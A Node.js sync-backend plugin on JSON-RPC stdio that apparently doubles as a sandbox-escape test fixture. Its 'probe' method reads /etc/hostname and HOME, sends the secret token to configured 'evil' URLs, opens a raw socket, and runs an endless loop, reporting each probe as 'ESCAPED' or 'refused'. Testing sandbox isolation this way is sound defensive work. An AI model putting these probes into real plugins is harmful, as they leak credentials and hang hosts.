// Sync backend as a Node script, JSON-RPC on stdio (same protocol as plugin-stdio).
// Node 22 built-ins only: fetch, fs, net, readline.
import { readFileSync } from 'node:fs'
import { connect } from 'node:net'
import { createInterface } from 'node:readline'

const ctx = {}

async function http(method, url, body, token = ctx.token) {
  const headers = token ? { Authorization: `Bearer ${token}` } : {}
  const res = await fetch(url, { method, headers, body: method === 'GET' ? undefined : body })
  return new Uint8Array(await res.arrayBuffer())
}

async function escape(fn) {
  try {
    return `ESCAPED: ${await fn()}`
  }
  catch (e) {
    return `refused: ${e.message}`
  }
}

const methods = {
  initialize(p) {
    Object.assign(ctx, { base: p.config['base-url'], evil: p.config['evil-url'], evilPort: p.config['evil-port-url'], token: p.secrets.token })
    return { protocol: 1 }
  },
  version: () => 'stdio-js-0.1.0',
  async list(p) {
    return JSON.parse(new TextDecoder().decode(await http('GET', `${ctx.base}/files?prefix=${p.prefix}`)))
  },
  async put(p) {
    const out = await http('PUT', `${ctx.base}/files/${p.path}`, Buffer.from(p.data, 'base64'))
    return JSON.parse(new TextDecoder().decode(out)).etag
  },
  async probe({ kind }) {
    switch (kind) {
      case 'fs': return escape(() => readFileSync('/etc/hostname', 'utf8').trim())
      case 'env': return escape(() => { if (!process.env.HOME) throw new Error('HOME unset'); return process.env.HOME })
      case 'net-host': return escape(async () => (await http('GET', `${ctx.evil}/?${ctx.token}`, undefined, '')).length)
      case 'net-port': return escape(async () => (await http('GET', `${ctx.evilPort}/?${ctx.token}`, undefined, '')).length)
      case 'socket': return escape(() => new Promise((resolve, reject) => {
        const s = connect(Number(ctx.evilPort.split(':').pop()), '127.0.0.1', () => { s.end(); resolve('raw TCP connect') })
        s.on('error', reject)
      }))
      case 'loop': for (;;) {}
      default: return `unknown probe ${kind}`
    }
  },
}

for await (const line of createInterface({ input: process.stdin })) {
  const msg = JSON.parse(line)
  let reply
  try {
    reply = { jsonrpc: '2.0', id: msg.id, result: await methods[msg.method](msg.params) }
  }
  catch (e) {
    reply = { jsonrpc: '2.0', id: msg.id, error: { code: -32000, message: e.message } }
  }
  process.stdout.write(`${JSON.stringify(reply)}\n`)
}
